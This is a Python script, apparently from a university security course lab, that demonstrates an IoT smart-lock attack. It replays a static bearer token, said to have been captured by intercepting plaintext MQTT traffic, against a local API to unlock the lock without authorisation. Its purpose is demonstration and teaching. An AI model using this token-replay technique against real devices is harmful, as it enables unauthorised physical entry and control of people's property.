import requests
import time
import sys

TARGET = "http://127.0.0.1:8080"
# Token harvested via Attack 2 (MitM interception of plaintext MQTT traffic)
INTERCEPTED_TOKEN = "iot-static-token-2024"

def print_slow(text, delay=0.03):
    for char in text:
        print(char, end="", flush=True)
        time.sleep(delay)
    print()

def banner():
    print("\n" + "=" * 60)
    print("  ELEC0138 — Attack 1: Unauthorised API Access")
    print("  Stage 2: Exploitation — Bearer Token Replay")
    print("=" * 60 + "\n")
    time.sleep(1)

def check_current_state():
    print_slow("[*] Querying current lock state...")
    try:
        response = requests.get(f"{TARGET}/api/lock/status", timeout=3)
        data = response.json()
        print_slow(f"    Device:  {data.get('device', 'unknown')}")
        print_slow(f"    Status:  {data.get('status', 'unknown').upper()}")
        print_slow(f"    Auth required on status endpoint: {data.get('auth_required', 'unknown')}")
        return data.get("status")
    except Exception as e:
        print_slow(f"[-] Could not reach target: {e}")
        sys.exit(1)

def demonstrate_failed_attempt():
    print_slow("\n[*] Demonstrating failed attempt with invalid token...")
    time.sleep(0.5)

    headers = {"Authorization": "Bearer wrong-token-123"}
    response = requests.post(
        f"{TARGET}/api/lock/unlock",
        headers=headers,
        json={"action": "unlock"}
    )
    print_slow(f"    Token used:    Bearer wrong-token-123")
    print_slow(f"    HTTP response: {response.status_code}")
    print_slow(f"    Server reply:  {response.json()}")
    print_slow(f"    Result:        REJECTED as expected\n")
    time.sleep(1)

def exploit():
    print_slow("[*] Replaying intercepted static bearer token...")
    print_slow(f"    Token: Bearer {INTERCEPTED_TOKEN}")
    print_slow(f"    Note:  Token harvested via MitM interception (Attack 2)")
    print_slow(f"           Token is static — does not expire or rotate")
    print_slow(f"           No CSRF protection or session binding enforced\n")
    time.sleep(1)

    print_slow("[*] Crafting HTTP POST request to /api/lock/unlock...")
    time.sleep(0.8)

    headers = {
        "Authorization": f"Bearer {INTERCEPTED_TOKEN}",
        "Content-Type": "application/json"
    }
    payload = {"action": "unlock"}

    print_slow(f"    POST {TARGET}/api/lock/unlock")
    print_slow(f"    Headers: Authorization: Bearer {INTERCEPTED_TOKEN}")
    print_slow(f"    Payload: {payload}\n")
    time.sleep(1)

    print_slow("[*] Sending request...")
    time.sleep(0.5)

    response = requests.post(
        f"{TARGET}/api/lock/unlock",
        headers=headers,
        json=payload
    )

    return response

def report_result(response):
    print()
    if response.status_code == 200:
        data = response.json()
        print_slow("=" * 60)
        print_slow("  ⚠️  EXPLOITATION SUCCESSFUL")
        print_slow("=" * 60)
        print_slow(f"\n  HTTP Status:   {response.status_code} OK")
        print_slow(f"  Server reply:  {data}")
        print_slow(f"\n  The smart lock has been unlocked without user authorisation.")
        print_slow(f"  The device accepted a replayed static token with no validation")
        print_slow(f"  of request origin or session context.")
        print_slow(f"\n  CIA Triad Impact:")
        print_slow(f"    Integrity:       VIOLATED — device state changed without consent")
        print_slow(f"    Confidentiality: VIOLATED — control access obtained by attacker")
        print_slow(f"\n  Check the dashboard at http://127.0.0.1:5000 to observe")
        print_slow(f"  the lock status change in real time.\n")
    else:
        print_slow(f"[-] Exploitation failed — HTTP {response.status_code}")
        print_slow(f"    {response.json()}\n")

if __name__ == "__main__":
    banner()
    time.sleep(1)

    print_slow(f"[*] Target:           {TARGET}")
    print_slow(f"[*] Intercepted token: Bearer {INTERCEPTED_TOKEN}\n")
    time.sleep(1)

    initial_state = check_current_state()
    print_slow(f"\n[*] Lock is currently: {initial_state.upper()}")
    time.sleep(1)

    demonstrate_failed_attempt()

    response = exploit()
    report_result(response)
